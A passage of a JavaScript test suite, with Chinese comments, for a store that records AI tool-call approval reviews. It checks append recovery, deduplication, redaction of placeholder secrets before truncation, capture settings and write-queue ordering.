test('ISS-680 首次追加先读取实际文件：末行无换行时先补换行，新行不粘进残行；重启后两行都可读', async (t) => {
  const dir = makeDir(t);
  const file = join(dir, 's1.jsonl');
  const prior = JSON.stringify({
    sessionId: 's1', reviewId: 's1:c0:review:a0', kind: 'review', approvalId: 'a0', callId: 'c0',
    toolName: 'pwsh', origin: 'main', startedAt: 1000, stage: 'reviewing', modelOutcome: 'allow',
    risk: 'low', rationale: '旧行', schemaVersion: SCHEMA_VERSION,
  });
  writeFileSync(file, prior, 'utf8'); // 旧行完整但没有结尾换行（末行残迹形态）。
  const store = createTraceStore({ dir });
  await store.init();
  assert.equal(await store.record(entry({ approvalId: 'a1' })), true);
  const text = readFileSync(file, 'utf8');
  assert.ok(text.startsWith(`${prior}\n`), '追加前补换行，不把新行粘到旧行末尾');
  const lines = text.trimEnd().split('\n');
  assert.equal(lines.length, 2);
  assert.equal(JSON.parse(lines[0]).approvalId, 'a0');
  assert.equal(JSON.parse(lines[1]).approvalId, 'a1');
  const reopened = createTraceStore({ dir });
  const listed = await reopened.list('s1');
  assert.equal(listed.readState, 'complete');
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['a0', 'a1']);
});

test('ISS-680 首次读取失败（非 ENOENT）不盲目追加：行留在内存缓冲；读取恢复后下一次写入按顺序补写', async () => {
  const base = memStoreFs();
  let readFail = true;
  const fs = {
    ...base,
    async readFile(path) {
      if (readFail && path.endsWith('/s1.jsonl')) throw Object.assign(new Error('EACCES'), { code: 'EACCES' });
      return base.readFile(path);
    },
  };
  const store = createTraceStore({ dir: 'mem', fs });
  await store.init();
  assert.equal(await store.record(entry({ approvalId: 'a1', rationale: '第一条' })), false);
  assert.equal(base.calls.appendFile, 0, '读失败时不盲目追加');
  assert.equal(store.hasUnpersisted('s1'), true, '未写出的事实如实保留');
  const pending = await store.list('s1');
  assert.equal(pending.status, 'failed');
  assert.equal(pending.readState, 'unreadable');
  readFail = false;
  assert.equal(await store.record(entry({ approvalId: 'a2', rationale: '第二条' })), true);
  await store.flush();
  const listed = await store.list('s1');
  assert.equal(listed.status, 'ok');
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['a1', 'a2'], '恢复后先补写旧缓冲，再写新行');
});

test('ISS-666 旧 maxRecords=0 不再跳过读取：list 读取记录文件，未持久化行与已落盘行都按实际返回', async () => {
  const base = memStoreFs();
  let reads = 0;
  const fs = {
    ...base,
    async readFile(path) {
      if (path.endsWith('.jsonl')) reads += 1;
      return base.readFile(path);
    },
  };
  const store = createTraceStore({ dir: 'mem', fs, maxRecords: 0 });
  await store.init();
  // 打开失败（EACCES）确认一个字节都没写入，下一次写入前按原序重试（design §8.5 第 4 条）。
  base.setAppendError(Object.assign(new Error('permission denied'), { code: 'EACCES' }));
  assert.equal(await store.record(entry({ approvalId: 'a1', rationale: '未落盘' })), false);
  const listed = await store.list('s1');
  assert.equal(listed.status, 'ok');
  assert.equal(listed.readState, 'complete');
  assert.equal(listed.damagedLines, 0);
  assert.equal(listed.tornLastLine, false);
  assert.equal(listed.hasUnpersisted, true);
  assert.equal(listed.records.length, 1);
  assert.equal(listed.records[0].approvalId, 'a1');
  assert.equal(listed.records[0].unpersisted, true);
  // 恢复写入后再次 list：已落盘行和先前未持久化行都返回。
  base.setAppendError(null);
  assert.equal(await store.record(entry({ approvalId: 'a2' })), true);
  await store.flush();
  const readsBeforeList = reads;
  const again = await store.list('s1');
  assert.ok(reads >= readsBeforeList, '同一实例再次 list 可复用已加载视图');
  assert.deepEqual(again.records.map((row) => row.approvalId).sort(), ['a1', 'a2']);
  assert.equal(again.hasUnpersisted, false);
  // 新存储实例没有已加载视图：旧 maxRecords=0 不再跳过文件读取，列表从文件读回全部记录。
  const reopened = createTraceStore({ dir: 'mem', fs, maxRecords: 0 });
  const readsBeforeReopen = reads;
  const fromDisk = await reopened.list('s1');
  assert.ok(reads > readsBeforeReopen, '新实例 list 读取记录文件');
  assert.deepEqual(fromDisk.records.map((row) => row.approvalId).sort(), ['a1', 'a2']);
});

test('新记录字段 modelSource/fallbackRecovery/rationaleTruncated/executionTimeMs/fallbackReason/shareReads 落盘并进详情', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  assert.equal(await store.record(entry({
    approvalId: 'a1',
    capture: 'summary',
    fallbackReason: 'route-suspended',
    fallbackRecovery: 'unconfirmed-exit-or-host-restart',
    modelSource: 'session',
    rationaleTruncated: true,
    executionTimeMs: 42,
    shareReads: true,
    streamExit: { status: 'exited-late', waitedMs: 1500 },
    missingScope: '对 D:\\Q\\proj 及其子目录授予 Users 完全控制',
    unverifiedFact: '已有授权是否覆盖本次权限变更',
  })), true);
  assert.equal(await store.record(entry({
    kind: 'settle', approvalId: 'a1', endedAt: 2000, finalOutcome: 'allowed-once', decisionSource: 'model',
    capture: 'summary', executionTimeMs: 42, shareReads: true,
  })), true);
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.record.fallbackReason, 'route-suspended');
  assert.equal(detail.record.fallbackRecovery, 'unconfirmed-exit-or-host-restart');
  assert.equal(detail.record.modelSource, 'session');
  assert.equal(detail.record.rationaleTruncated, true);
  assert.equal(detail.record.executionTimeMs, 42);
  assert.equal(detail.record.shareReads, true);
  assert.deepEqual(detail.record.streamExit, { status: 'exited-late', waitedMs: 1500 });
  assert.equal(detail.record.missingScope, '对 D:\\Q\\proj 及其子目录授予 Users 完全控制', '模型范围字段随记录落盘并可回读');
  assert.equal(detail.record.unverifiedFact, '已有授权是否覆盖本次权限变更', '模型未核实事实随记录落盘并可回读');
});

test('审查内压缩：模型调用与压缩调用次数、步骤、来源映射和续查位置落盘并进详情', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  assert.equal(await store.record(entry({
    approvalId: 'a1',
    capture: 'summary',
    modelCalls: 3,
    compressionCalls: 1,
    compression: {
      label: 'Compacting review context',
      calls: [{ callSeq: 2, purpose: 'compression', outcome: 'adopted', tools: 'none' }],
      summaries: [{ sources: [{ kind: 'material-block', sessionId: 's1', seq: 1 }], gaps: [], resume: ['history_page scope=current eventSeq=1 offset=0'] }],
    },
  })), true);
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.record.modelCalls, 3);
  assert.equal(detail.record.compressionCalls, 1);
  assert.equal(detail.record.compression.label, 'Compacting review context');
  assert.equal(detail.record.compression.calls[0].purpose, 'compression');
  assert.equal(detail.record.compression.summaries[0].resume[0], 'history_page scope=current eventSeq=1 offset=0');
  assert.equal(detail.record.compression.summaries[0].sources[0].seq, 1);
});

test('ISS-580／design §5.5、§8.4：记录侧先按完整理由脱敏再按 4000 字符限长，只保存了部分时才标 rationaleTruncated；与生成截断分列', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir, captureTier: 'summary' });
  await store.init();
  // 恰好 4000 字符：不裁、不标。
  await store.record(entry({ approvalId: 'exact', rationale: 'x'.repeat(RATIONALE_MAX_CHARS) }));
  const exact = await store.detail('s1', 'exact');
  assert.equal(exact.record.rationale.length, RATIONALE_MAX_CHARS);
  assert.equal(exact.record.rationaleTruncated, undefined, '恰好 4000 字符不标记录裁剪');
  assert.equal(exact.record.truncated, undefined, '没有生成截断时不标 truncated');

  // 超过 4000：记录侧裁剪并标 rationaleTruncated；truncated 不受影响（二者不合并）。
  await store.record(entry({ approvalId: 'long', rationale: 'y'.repeat(RATIONALE_MAX_CHARS + 25) }));
  const long = await store.detail('s1', 'long');
  assert.equal(long.record.rationaleTruncated, true);
  assert.equal(long.record.truncated, undefined, '记录裁剪不得写成生成截断');
  const saved = Array.from(long.record.rationale);
  assert.equal(saved.length, RATIONALE_MAX_CHARS + 1, '前 4000 字符加省略号');
  assert.equal(saved.slice(0, RATIONALE_MAX_CHARS).join(''), 'y'.repeat(RATIONALE_MAX_CHARS), '保留的是理由开头，不改动正文');
  assert.equal(saved[RATIONALE_MAX_CHARS], '…');

  // 磁盘与内存行一致：落盘行同样带裁剪后的理由与标记。
  const disk = readFileSync(join(dir, 's1.jsonl'), 'utf8').split('\n').filter(Boolean).map((line) => JSON.parse(line));
  const diskLong = disk.find((row) => row.approvalId === 'long');
  assert.equal(diskLong.rationaleTruncated, true);
  assert.equal(diskLong.rationale, long.record.rationale);

  // 真实生成截断由调用方按 finish 记录，与理由长度无关：短理由也可以同时带 truncated=true。
  await store.record(entry({ approvalId: 'gen', rationale: 'short', truncated: true }));
  const gen = await store.detail('s1', 'gen');
  assert.equal(gen.record.truncated, true);
  assert.equal(gen.record.rationaleTruncated, undefined, '短理由不因生成截断而标记录裁剪');
});

test('ISS-580：记录侧先脱敏后裁剪，跨 4000 字符边界的敏感值不会只剩原文前缀', async (t) => {
  const dir = makeDir(t);
  const seen = [];
  // 敏感值跨过 4000 字符边界：若先截前 4000 字符再脱敏，出口规则只能匹配到前缀，记录里会留下原文片段。
  const secret = 'AKIA-SECRET-KEY-0123456789';
  const rationale = `${'a'.repeat(3990)}${secret}${'b'.repeat(20)}`;
  assert.ok(rationale.length > RATIONALE_MAX_CHARS && rationale.indexOf(secret) + secret.length > RATIONALE_MAX_CHARS);
  const store = createTraceStore({
    dir,
    redact: async (text) => {
      seen.push(text);
      return text.replace(/AKIA-[A-Z0-9-]+/u, '[redacted]');
    },
  });
  await store.init();
  await store.record(entry({ approvalId: 'x', rationale }));
  const detail = await store.detail('s1', 'x');
  // 脱敏发生在裁剪之前：传给脱敏函数的是完整理由，不是裁短后的前缀。
  assert.ok(seen.includes(rationale), '脱敏应作用于完整理由');
  assert.ok(!detail.record.rationale.includes('AKIA-SECRET-KEY'), '裁剪后的理由不得残留敏感值原文');
  assert.ok(!detail.record.rationale.includes('AKIA-SECRET'), '跨界处不得只剩原文前缀');
  assert.equal(detail.record.rationaleTruncated, true);
  assert.equal(Array.from(detail.record.rationale).length, RATIONALE_MAX_CHARS + 1);
});

test('ISS-580：capture=off 不保存理由，也不标记录裁剪；未脱敏、未采集都不据此标记', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir, capture: 'off' });
  await store.init();
  await store.record(entry({ approvalId: 'off', rationale: 'z'.repeat(RATIONALE_MAX_CHARS + 5), modelOutcome: 'allow' }));
  const detail = await store.detail('s1', 'off');
  assert.equal(detail.record.rationale, undefined, 'off 档不保存理由');
  assert.equal(detail.record.rationaleTruncated, undefined, '没有保存任何理由时不得标记录裁剪');
  // 只脱敏未超长：不标。
  const store2 = createTraceStore({ dir: makeDir(t), redact: async (text) => text.replace(/secret/u, '[redacted]') });
  await store2.init();
  await store2.record(entry({ approvalId: 'red', rationale: 'has secret inside' }));
  const red = await store2.detail('s1', 'red');
  assert.equal(red.record.rationale, 'has [redacted] inside');
  assert.equal(red.record.rationaleTruncated, undefined, '仅脱敏不标记录裁剪');
});

test('design §8.1：capture=off 的首次行与残留更新行都不保存旧 missingScope／unverifiedFact 模型字段', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  await store.record(entry({
    approvalId: 'off-old',
    capture: 'off',
    missingScope: '生产配置的写入',
    unverifiedFact: '该项操作是否属于本次任务',
  }));
  assert.equal(await store.record({
    sessionId: 's1',
    approvalId: 'off-old',
    callId: 'c1',
    kind: 'settle',
    capture: 'off',
    finalOutcome: 'allowed-once',
    decisionSource: 'model',
    update: true,
    residualId: 'r-old',
    streamExit: { status: 'unconfirmed', waitedMs: 5, exitPath: 'window-elapsed' },
    missingScope: '更新行里的旧范围',
    unverifiedFact: '更新行里的旧事实',
  }), true);
  const lines = readFileSync(join(dir, 's1.jsonl'), 'utf8').split('\n').filter(Boolean).map((line) => JSON.parse(line));
  assert.equal(lines.length, 2, '初次行与更新行都已写入');
  for (const [index, row] of lines.entries()) {
    assert.equal(row.missingScope, undefined, `第 ${index + 1} 行不得带旧 missingScope`);
    assert.equal(row.unverifiedFact, undefined, `第 ${index + 1} 行不得带旧 unverifiedFact`);
    assert.equal(row.rationale, undefined, `第 ${index + 1} 行仍按 off 不保存理由`);
  }
  const detail = await store.detail('s1', 'off-old');
  assert.equal(detail.record.missingScope, undefined);
  assert.equal(detail.record.unverifiedFact, undefined);
  assert.equal(detail.record.streamExit.status, 'unconfirmed', '更新行的非正文事实仍保留');
});
test('退役读取设置不影响读取：config 里的旧 maxBytes/maxRecords 不裁剪详情或列表、不改磁盘；写入档仍按行上的请求快照', async (t) => {
  const dir = makeDir(t);
  // 设置页保存后宿主原地更新配置；旧读取字段已退役，只改 config 读取器的返回值也不改变读取结果。
  let cfg = { ui: { trace: { capture: 'full', maxRecords: 50, maxBytes: 8192 } } };
  const runtime = createRuntime({
    config: { read: () => ({ ok: true, cfg }) },
    lifecycle: createLifecycle({ stopWaitMs: 500 }),
    recordsDir: dir,
    writeAudit: () => {},
    log: { warn: () => {} },
  });
  await runtime.store.init();
  // 行上的 capture 是运行时在请求进入时落下的快照（runtime.js reviewRowOf），全文超过旧默认 8192 字节。
  const input = `${'x'.repeat(9000)}结束`;
  const settled = (approvalId, callId, text) => entry({ approvalId, callId, capture: 'full', kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model', input: text });
  await runtime.store.record(settled('a1', 'c1', input));
  await runtime.store.record(settled('a2', 'c2', 'y'.repeat(100)));
  const file = join(dir, 's1.jsonl');
  const diskBefore = readFileSync(file, 'utf8');
  assert.equal(JSON.parse(diskBefore.split('\n')[0]).input, input, '前置：磁盘行是全文，写入侧不按旧 maxBytes 截断');

  // (a) 旧默认 8192 与热改后的 0/262144/4096：读取都返回完整详情，不再按旧字节上限裁剪。
  for (const [maxBytes, label] of [[8192, '旧默认 8192'], [0, '旧 0 值'], [262144, '放大'], [4096, '缩小']]) {
    cfg = { ui: { trace: { capture: 'full', maxRecords: 50, maxBytes } } };
    const shown = await runtime.traceRecord('s1', 'a1');
    assert.equal(shown.status, 'ok');
    assert.equal(shown.record.input, input, `${label}：详情返回全文`);
    assert.equal(shown.record.capture, 'full');
    assert.equal(readFileSync(file, 'utf8'), diskBefore, `${label}：读取不改变磁盘`);
  }

  // 旧 maxRecords 热改（1→50→0）：列表始终返回全部已保存记录，磁盘不变。
  assert.equal((await runtime.traceRecords('s1')).records.length, 2, '前置：两条都在列表');
  for (const maxRecords of [1, 0, 50]) {
    cfg = { ui: { trace: { capture: 'full', maxRecords, maxBytes: 4096 } } };
    const listed = await runtime.traceRecords('s1');
    assert.deepEqual(listed.records.map((row) => row.approvalId), ['a1', 'a2'], `旧 maxRecords=${maxRecords} 不限制列表`);
    assert.equal(readFileSync(file, 'utf8'), diskBefore, '旧 maxRecords 不删除磁盘记录');
  }
  assert.equal((await runtime.traceRecord('s1', 'a1')).record.input, input, '详情仍可读全文');

  // 写入档不随读取改变：config 的 capture 热改为 off 并读取后，带请求进入时快照 capture=full 的新行仍全文落盘。
  cfg = { ui: { trace: { capture: 'off', maxRecords: 50, maxBytes: 8192 } } };
  await runtime.traceRecords('s1');
  await runtime.store.record(settled('a3', 'c3', input));
  const diskRows = readFileSync(file, 'utf8').split('\n').filter(Boolean).map((line) => JSON.parse(line));
  assert.equal(diskRows.length, 3);
  assert.equal(diskRows[2].capture, 'full');
  assert.equal(diskRows[2].input, input, '写入档按行上的请求快照（full），读取不改变它');
  assert.equal((await runtime.traceRecord('s1', 'a3')).record.input, input, '详情仍返回全文，不按旧 maxBytes 裁剪显示');
});

// ── 内存文件系统、可控时钟与计时器（ISS-593／595／596 的回归装置）────────────

/**
 * 记录存储用到的 `fs` 子集的内存实现：mtime 取注入时钟，目录按路径登记。
 * `hooks.beforeStat`／`beforeUnlink` 可在清扫的扫描或删除前挂起，把一次写入插进两者之间。
 */
function memStoreFs(now = Date.now) {
  const files = new Map();
  const dirs = new Set();
  const hooks = { beforeStat: null, beforeUnlink: null };
  const calls = { appendFile: 0, unlink: 0 };
  let appendError = null;
  let appendErrorFor = null;
  const fail = (code) => Object.assign(new Error(code), { code });
  const parent = (path) => path.slice(0, path.lastIndexOf('/'));
  const base = (path) => path.slice(path.lastIndexOf('/') + 1);
  return {
    files,
    hooks,
    calls,
    setAppendError(error) { appendError = error; },
    /** 只让匹配的行写失败，其余写入照常成功：用于验证后续写入前的定向重试。 */
    setAppendErrorFor(predicate) { appendErrorFor = predicate; },
    async mkdir(dir) { dirs.add(dir); },
    async writeFile(path, data) { files.set(path, { content: String(data), mtimeMs: now() }); dirs.add(parent(path)); },
    async appendFile(path, data) {
      calls.appendFile += 1;
      if (appendError !== null) throw appendError;
      if (appendErrorFor !== null && appendErrorFor(path, String(data)) === true) throw fail('ENOSPC');
      files.set(path, { content: `${files.get(path)?.content ?? ''}${String(data)}`, mtimeMs: now() });
      dirs.add(parent(path));
    },
    async readFile(path) {
      const file = files.get(path);
      if (file === undefined) throw fail('ENOENT');
      return file.content;
    },
    async readdir(dir) {
      if (!dirs.has(dir)) throw fail('ENOENT');
      const names = new Set();
      for (const path of files.keys()) if (parent(path) === dir) names.add(base(path));
      for (const path of dirs) if (path !== dir && parent(path) === dir) names.add(base(path));
      return [...names];
    },
    async stat(path) {
      await hooks.beforeStat?.(path);
      const file = files.get(path);
      if (file !== undefined) return { size: Buffer.byteLength(file.content, 'utf8'), mtimeMs: file.mtimeMs };
      if (dirs.has(path)) return { size: 0, mtimeMs: 0 };
      throw fail('ENOENT');
    },
    async unlink(path) {
      await hooks.beforeUnlink?.(path);
      if (!files.has(path)) throw fail('ENOENT');
      files.delete(path);
      calls.unlink += 1;
    },
  };
}

/** 可控时钟：每次读数前进 1 毫秒，让连续写入的 mtime 与 `lastWriteAt` 可区分。 */
function steppingClock(start = 1_700_000_000_000) {
  let at = start;
  return { now: () => { at += 1; return at; }, advance: (ms) => { at += ms; } };
}

/** 可控计时器：记录到点顺序，由测试显式触发。 */
function fakeTimers() {
  const timers = new Map();
  let nextId = 1;
  return {
    setTimeout: (fn, ms) => {
      const handle = { id: nextId, fn, ms, unref() {} };
      nextId += 1;
      timers.set(handle.id, handle);
      return handle;
    },
    clearTimeout: (handle) => { timers.delete(handle?.id); },
    pending: () => [...timers.values()].map((item) => item.ms),
    async fireNext() {
      const entry = timers.entries().next();
      if (entry.done) return false;
      timers.delete(entry.value[0]);
      entry.value[1].fn();
      return true;
    },
  };
}

/** 让微任务与立即执行的异步段落跑完。 */
async function ticks(rounds = 30) {
  for (let index = 0; index < rounds; index += 1) await new Promise((resolve) => setImmediate(resolve));
}

/** 读取类调用必须有界：超时按失败报告，不让测试或页面无限等待。 */
async function within(promise, label, timeoutMs = 2000) {
  let timer;
  const timeout = new Promise((_, reject) => {
    timer = setTimeout(() => reject(new Error(`${label} 超过 ${timeoutMs} ms 未返回`)), timeoutMs);
    timer.unref?.();
  });
  try {
    return await Promise.race([promise, timeout]);
  } finally {
    clearTimeout(timer);
  }
}

/** 等到条件成立（真实 setImmediate 轮转，测试专用）。 */
async function until(predicate, label, timeoutMs = 2000) {
  const started = Date.now();
  for (;;) {
    if (predicate()) return;
    if (Date.now() - started > timeoutMs) throw new Error(`until timeout: ${label}`);
    await new Promise((resolve) => setImmediate(resolve));
  }
}

const mask = async (text) => text.replaceAll('SECRET', '***');

// ── design v7 §7.4、§8.4：残留更新行按 (residualId, eventKind) 摄取去重 ────────

test('v7 残留更新行：同一 (residualId, eventKind) 只摄取一次，初始 unconfirmed 与 exited-late 各一条并按最新读取', async () => {
  const fs = memStoreFs();
  const store = createTraceStore({ dir: 'mem', fs });
  await store.init();
  await store.record(entry({ kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model' }));
  const base = { sessionId: 's1', approvalId: 'a1', callId: 'c1', kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model', update: true };
  const unconfirmed = { ...base, residualId: 'r1', streamExit: { status: 'unconfirmed', waitedMs: 20, exitPath: 'window-elapsed' } };
  assert.equal(await store.record(unconfirmed), true);
  assert.equal(await store.record(unconfirmed), true, '重复的初始更新行已交付，返回成功不重写');
  const exited = { ...base, residualId: 'r1', streamExit: { status: 'exited-late', waitedMs: 40, lateChunksDropped: 1 } };
  assert.equal(await store.record(exited), true);
  assert.equal(await store.record(exited), true, '重复的 exited-late 更新行同样按幂等交付');
  assert.equal(await store.record({ ...base, residualId: 'r1', streamExit: { status: 'exited-late', waitedMs: 99, lateChunksDropped: 0 } }), true);
  const lines = fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line));
  assert.equal(lines.length, 3, 'settle 行 + 一条初始行 + 一条退出更新行，重复不追加');
  assert.deepEqual(lines.slice(1).map((line) => line.streamExit.status), ['unconfirmed', 'exited-late']);
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.record.streamExit.status, 'exited-late', '读取以最新更新行为准');
  assert.equal(detail.record.residualId, 'r1');
  // 重启后从磁盘重放：磁盘上重复的同一事件行也只摄取一次。
  const content = fs.files.get('mem/s1.jsonl').content;
  fs.files.get('mem/s1.jsonl').content = `${content}${JSON.stringify(lines[2])}\n`;
  const restarted = createTraceStore({ dir: 'mem', fs });
  const listed = await restarted.list('s1');
  assert.equal(listed.records.length, 1);
  const loaded = await restarted.detail('s1', 'a1');
  assert.equal(loaded.record.residualId, 'r1');
  assert.equal(loaded.record.streamExit.status, 'exited-late');
});

test('残留更新行写失败：存储不重写同一事件，后续普通追加也不代为重试', async () => {
  const fs = memStoreFs();
  let fail = false;
  const append = fs.appendFile.bind(fs);
  fs.appendFile = async (path, data) => {
    // 打开失败确认未追加，可重试；结果不确定的失败按 §8.5 不重试，另见专门的用例。
    if (fail) throw Object.assign(new Error('permission denied'), { code: 'EACCES' });
    return append(path, data);
  };
  const store = createTraceStore({ dir: 'mem', fs });
  await store.init();
  await store.record(entry({ kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model' }));
  fail = true;
  const update = { sessionId: 's1', approvalId: 'a1', callId: 'c1', kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model', update: true, residualId: 'r2', streamExit: { status: 'unconfirmed', waitedMs: 5, exitPath: 'window-elapsed' } };
  assert.equal(await store.record(update), false);
  const failedDetail = await store.detail('s1', 'a1');
  assert.equal(failedDetail.record.persisted, false);
  assert.equal(store.hasUnpersisted('s1'), true);
  fail = false;
  assert.equal(await store.record(update), false, '重复提交不重写结果不确定的事件');
  assert.equal(await store.record(entry({ approvalId: 'a2', callId: 'c2' })), true);
  const lines = fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line));
  assert.equal(lines.length, 2);
  assert.ok(lines.every((row) => !row.residualId));
  assert.equal((await store.detail('s1', 'a1')).record.persisted, false);
});

test('v7 同文件新旧存储实例：新实例的普通写入等待旧实例已认领的残留写入结束，不交错', async () => {
  const fs = memStoreFs();
  let hold = false;
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const oldStore = createTraceStore({ dir: 'mem', fs, redact: async (text) => { if (hold) await gate; return text; } });
  await oldStore.init();
  await oldStore.record(entry({ kind: 'settle', approvalId: 'old-a1', callId: 'old-a1', finalOutcome: 'allowed-once', decisionSource: 'model' }));
  hold = true;
  const claim = oldStore.record(entry({ kind: 'settle', approvalId: 'old-a1', callId: 'old-a1', finalOutcome: 'allowed-once', decisionSource: 'model', update: true, residualId: 'r3', streamExit: { status: 'exited-late', waitedMs: 10 } }));
  await ticks();
  const newStore = createTraceStore({ dir: 'mem', fs });
  let newDone = false;
  const fresh = newStore.record(entry({ approvalId: 'new-a2', callId: 'new-a2', kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model' })).then((value) => { newDone = true; return value; });
  await ticks();
  assert.equal(newDone, false, '旧实例写入未结清时新实例不写同一文件');
  assert.equal(fs.files.get('mem/s1.jsonl').content.includes('new-a2'), false);
  release();
  assert.equal(await claim, true);
  assert.equal(await fresh, true);
  const lines = fs.files.get('mem/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line));
  assert.deepEqual(lines.map((line) => line.approvalId), ['old-a1', 'old-a1', 'new-a2'], '旧更新行先落盘，新记录随后追加');
});

test('v8 残留记录字段：streamExit 携带 exitPath 与 waitResult，读取以最新更新行为准', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  const base = entry({ kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model' });
  assert.equal(await store.record(base), true);
  const initial = { ...base, update: true, residualId: 'r-v8-1', streamExit: { status: 'unconfirmed', waitedMs: 120, exitPath: 'unavailable', waitResult: 'pending' } };
  assert.equal(await store.record(initial), true);
  const late = { ...base, update: true, residualId: 'r-v8-1', streamExit: { status: 'exited-late', waitedMs: 400, exitPath: 'window-elapsed', waitResult: 'returned', lateChunksDropped: 1 } };
  assert.equal(await store.record(late), true);
  const lines = readFileSync(join(dir, 's1.jsonl'), 'utf8').trim().split('\n').map((line) => JSON.parse(line));
  assert.equal(lines.length, 3, '结算行 + 初始更新行 + 迟到退出更新行');
  assert.deepEqual(lines[1].streamExit, { status: 'unconfirmed', waitedMs: 120, exitPath: 'unavailable', waitResult: 'pending' });
  assert.deepEqual(lines[2].streamExit, { status: 'exited-late', waitedMs: 400, exitPath: 'window-elapsed', waitResult: 'returned', lateChunksDropped: 1 });
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.record.streamExit.exitPath, 'window-elapsed');
  assert.equal(detail.record.streamExit.waitResult, 'returned');
  assert.equal(detail.record.streamExit.status, 'exited-late');
});

test('v8 文件写队列：进程级按文件 FIFO、队首操作类型与排队数可见，空闲后清掉', async () => {
  const path = `mem-v8-queue-${Date.now()}-${Math.random().toString(16).slice(2)}.jsonl`;
  const order = [];
  let releaseFirst;
  let releaseSecond;
  const firstGate = new Promise((resolve) => { releaseFirst = resolve; });
  const secondGate = new Promise((resolve) => { releaseSecond = resolve; });
  const first = runWithFileWriteQueue(path, async () => {
    order.push('first-start');
    await firstGate;
    order.push('first-end');
    return 'first';
  }, 'append');
  const second = runWithFileWriteQueue(path, async () => {
    order.push('second-start');
    await secondGate;
    order.push('second-end');
    return 'second';
  }, 'audit-append');
  try {
    // 队首操作在首个任务真正开始前就计入；新操作排在队首后。
    assert.deepEqual(fileWritersSnapshot().find((item) => item.path === path), { path, headOperation: 'append', queued: 1 });
    releaseFirst();
    assert.equal(await first, 'first');
    await ticks();
    assert.deepEqual(order, ['first-start', 'first-end', 'second-start']);
    assert.deepEqual(fileWritersSnapshot().find((item) => item.path === path), { path, headOperation: 'append', queued: 0 }, '队首换成下一个操作（audit-append 归一为 append），排队数归零');
    releaseSecond();
    assert.equal(await second, 'second');
    assert.deepEqual(order, ['first-start', 'first-end', 'second-start', 'second-end']);
    assert.equal(fileWritersSnapshot().some((item) => item.path === path), false, '空闲后不再列出');
  } finally {
    releaseFirst();
    releaseSecond();
    await Promise.allSettled([first, second]);
  }
});

// ── ISS-595：内存、回读与失败暂存都遵守记录出口规则 ────────────────────────

test('ISS-595：内存行在出口处理完成前不持有原文，处理后与落盘一致；详情不再返回规则本应遮蔽的原文', async () => {
  const fs = memStoreFs();
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const store = createTraceStore({ dir: 'mem', fs, redact: async (text) => { await gate; return mask(text); } });
  await store.init();
  const pending = store.record(entry({ requestReason: 'deploy with SECRET token', rationale: 'uses SECRET', toolArgsSummary: 'echo SECRET' }));
  try {
    await ticks();
    const before = await store.detail('s1', 'a1');
    assert.equal(before.status, 'ok');
    assert.equal(before.record.persisted, false, '写入仍在途');
    assert.equal(before.record.requestReason, null, '处理完成前详情不给出正文字段（字段留空为 null）');
    assert.equal(JSON.stringify(before.record).includes('SECRET'), false, '整条详情不含原文');
  } finally {
    release();
  }
  assert.equal(await pending, true);
  const after = await store.detail('s1', 'a1');
  assert.equal(after.record.persisted, true);
  assert.equal(after.record.requestReason, 'deploy with *** token');
  assert.equal(after.record.rationale, 'uses ***');
  assert.equal(after.record.toolArgsSummary, 'echo ***');
  const diskLine = fs.files.get('mem/s1.jsonl').content.trim();
  assert.equal(diskLine.includes('SECRET'), false, '磁盘已遮蔽');
  assert.equal(JSON.parse(diskLine).requestReason, 'deploy with *** token', '内存与磁盘是同一份处理结果');
  // 同一审批重复登记不生效，也不改动已登记的内存行。
  assert.equal(await store.record(entry({ requestReason: 'again SECRET' })), false);
  assert.equal((await store.detail('s1', 'a1')).record.requestReason, 'deploy with *** token');
});

test('ISS-668：参数摘要不在构成时截短，完整命令文本交给记录出口先处理后裁剪', () => {
  const secret = 'password=s3cretpw';
  const command = `${'A'.repeat(235)}${secret}`;
  const summary = argsSummaryOf({ command });
  assert.ok(summary.startsWith(command), '命令文本不在构成摘要时截短');
  assert.ok(summary.includes(secret), '完整敏感值留给出口规则匹配');
  assert.equal(argsSummaryOf({ command: 'npm run build' }), 'npm run build [command]', '短命令仍带键名');
  assert.equal(argsSummaryOf('raw text'), 'raw text', '非对象参数原样交给出口');
  assert.equal(
    argsSummaryOf({ file_path: 'D:\\out\\report.txt', content: 'SECRET body', justification: 'write report', sandbox_permissions: 'danger-full-access' }),
    'file_path=D:\\out\\report.txt [file_path,content,justification,sandbox_permissions]',
    '非命令工具展示操作目标路径，不复制正文',
  );
  assert.equal(
    argsSummaryOf({ code: 'fs.writeFileSync(p, body)', description: '汇总订单到文件', justification: '用户要求', sandbox_permissions: 'danger-full-access' }),
    'description=汇总订单到文件 [code,description,justification,sandbox_permissions]',
    '非命令工具无路径时展示简短说明，不复制代码',
  );
  assert.equal(argsSummaryOf({ content: 'SECRET body' }), '[content]', '仅有正文时只列键名');
});

test('ISS-668：参数摘要与工作目录先按出口规则处理再裁剪，跨边界敏感值不残留原文前缀', async () => {
  const fs = memStoreFs();
  const secret = 'password=s3cretpw';
  const store = createTraceStore({ dir: 'mem', fs, redact: async (text) => text.replaceAll(secret, '[redacted]') });
  await store.init();
